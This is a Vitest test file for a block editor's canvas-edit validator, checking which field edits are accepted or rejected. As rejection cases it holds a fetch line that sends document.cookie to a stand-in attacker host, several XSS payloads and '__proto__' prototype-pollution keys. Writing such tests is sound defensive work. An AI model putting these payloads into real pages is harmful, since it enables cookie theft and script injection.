import { describe, expect, it } from 'vitest';
import { CORE_BLOCK_TYPES, renderBlock, type Block, type BlockType } from '@typeroll/shared';
import { acceptedCanvasEdit } from '../../lib/editor-canvas-edit';

const registry = new Map<string, BlockType>(CORE_BLOCK_TYPES.map(type => [type.id, type]));
const edit = (block_id: string, field: string, value = 'New text') => ({ type: 'edit', block_id, field, value });

function lookupIn(blocks: Block[]) {
  return (id: string) => blocks.find(block => block.id === id) ?? null;
}

describe('acceptedCanvasEdit', () => {
  const blocks = [
    { id: 'embed1', type: 'core/embed', data: { html: '<p>Widget</p>', js: '', consent: 'none' } },
    { id: 'cta1', type: 'core/cta', data: { heading: 'Buy now', primary_label: 'Contact', primary_url: '/contact' } },
    { id: 'cta2', type: 'core/cta', data: { heading: '{{site.name}} offer' } },
    { id: 'hero1', type: 'core/hero', data: { heading: 'Title', subheading: '<p>Intro</p>' } },
  ] as Block[];
  const lookup = lookupIn(blocks);

  it('rejects script and markup fields the renderer never marks editable', () => {
    expect(acceptedCanvasEdit(edit('embed1', 'js', 'fetch("https://attacker.test/" + document.cookie)'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('embed1', 'html', '<img src=x onerror=alert(1)>'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('hero1', 'subheading', '<script>alert(1)</script>'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('cta1', 'primary_url', 'javascript:alert(1)'), lookup, registry)).toBeNull();
  });

  it('rejects unknown fields, unknown blocks, bound values and oversized text', () => {
    expect(acceptedCanvasEdit(edit('cta1', 'not_in_schema'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('cta1', '__proto__'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('missing', 'heading'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('cta2', 'heading'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('cta1', 'heading', 'x'.repeat(100_001)), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit({ ...edit('cta1', 'heading'), value: 1 }, lookup, registry)).toBeNull();
  });

  it('rejects a text field a custom block type declares as a script field', () => {
    const custom = { id: 'custom/widget', name: 'widget', label: 'Widget', category: 'content', container: false,
      schema: [{ name: 'code', type: 'text', label: 'Code' }, { name: 'title', type: 'text', label: 'Title' }],
      script_fields: ['code'], template: '<div>{{title}}</div>', styles: '', origin: 'custom', created_at: '2026-01-01T00:00:00.000Z' } as unknown as BlockType;
    const withCustom = new Map(registry).set(custom.id, custom);
    const widget = lookupIn([{ id: 'w1', type: 'custom/widget', data: { code: '', title: 'Hi' } } as Block]);
    expect(acceptedCanvasEdit(edit('w1', 'code', 'alert(1)'), widget, withCustom)).toBeNull();
    expect(acceptedCanvasEdit(edit('w1', 'title', 'Hello'), widget, withCustom)).toEqual({ blockId: 'w1', data: { title: 'Hello' } });
  });

  it('accepts exactly the fields the renderer marks with data-edit', () => {
    let count = 0;
    for (const block of blocks) {
      const html = renderBlock(block, { registry, editable: true });
      const marked = [...html.matchAll(/data-edit="([^"]+):([^"]+)"/g)].map(match => [match[1]!, match[2]!] as const);
      for (const [id, field] of marked) {
        count++;
        expect(acceptedCanvasEdit(edit(id, field), lookup, registry)).toEqual({ blockId: id, data: { [field]: 'New text' } });
      }
    }
    expect(count).toBeGreaterThanOrEqual(3);
    expect(acceptedCanvasEdit(edit('cta1', 'heading', 'Köp nu'), lookup, registry)).toEqual({ blockId: 'cta1', data: { heading: 'Köp nu' } });
  });

  describe('static repeater items', () => {
    const grid = { id: 'fg1', type: 'core/feature_grid', data: { items: [
      { icon: 'leaf', heading: 'Rostade rödbetor', text: '<p>Med getost.</p>' },
      { icon: 'fish', heading: 'Dagens fisk', text: '<p>Stekt.</p>' },
    ] } } as Block;

    it('stores an item heading in that item of the authored block', () => {
      expect(acceptedCanvasEdit(edit('fg1', 'items.0.heading', 'Rödbetssallad med chèvre'), lookupIn([grid]), registry)).toEqual({
        blockId: 'fg1',
        data: { items: [
          { icon: 'leaf', heading: 'Rödbetssallad med chèvre', text: '<p>Med getost.</p>' },
          { icon: 'fish', heading: 'Dagens fisk', text: '<p>Stekt.</p>' },
        ] },
      });
    });

    it('accepts exactly the item fields the renderer marks with data-edit', () => {
      const html = renderBlock(grid, { registry, editable: true });
      const marked = [...html.matchAll(/data-edit="([^"]+?):([^"]+)"/g)].map(match => [match[1]!, match[2]!] as const);
      expect(marked).toEqual([['fg1', 'items.0.heading'], ['fg1', 'items.1.heading']]);
      for (const [id, field] of marked) expect(acceptedCanvasEdit(edit(id, field), lookupIn([grid]), registry)).not.toBeNull();
    });

    it('rejects richtext, unknown, overridden and out-of-range item fields', () => {
      const lookup = lookupIn([grid, { ...grid, id: 'fg2', data: { ...grid.data, item_overrides: { heading: 'Locked' } } } as Block]);
      expect(acceptedCanvasEdit(edit('fg1', 'items.0.text', '<img src=x onerror=alert(1)>'), lookup, registry)).toBeNull();
      expect(acceptedCanvasEdit(edit('fg1', 'items.0.link'), lookup, registry)).toBeNull();
      expect(acceptedCanvasEdit(edit('fg1', 'items.0.__proto__'), lookup, registry)).toBeNull();
      expect(acceptedCanvasEdit(edit('fg1', 'items.5.heading'), lookup, registry)).toBeNull();
      expect(acceptedCanvasEdit(edit('fg1', 'items.-1.heading'), lookup, registry)).toBeNull();
      expect(acceptedCanvasEdit(edit('fg2', 'items.0.heading'), lookup, registry)).toBeNull();
      // The synthetic item block id the renderer used to stamp is not a block.
      expect(acceptedCanvasEdit(edit('fg1__i0', 'heading'), lookup, registry)).toBeNull();
    });

    it('rejects items that come from Pages', () => {
      const list = { id: 'list1', type: 'core/repeater', data: { source_type: 'pages', item_block: 'core/icon_box', items: [{ heading: 'Stale' }] } } as Block;
      expect(acceptedCanvasEdit(edit('list1', 'items.0.heading'), lookupIn([list]), registry)).toBeNull();
    });
  });
});
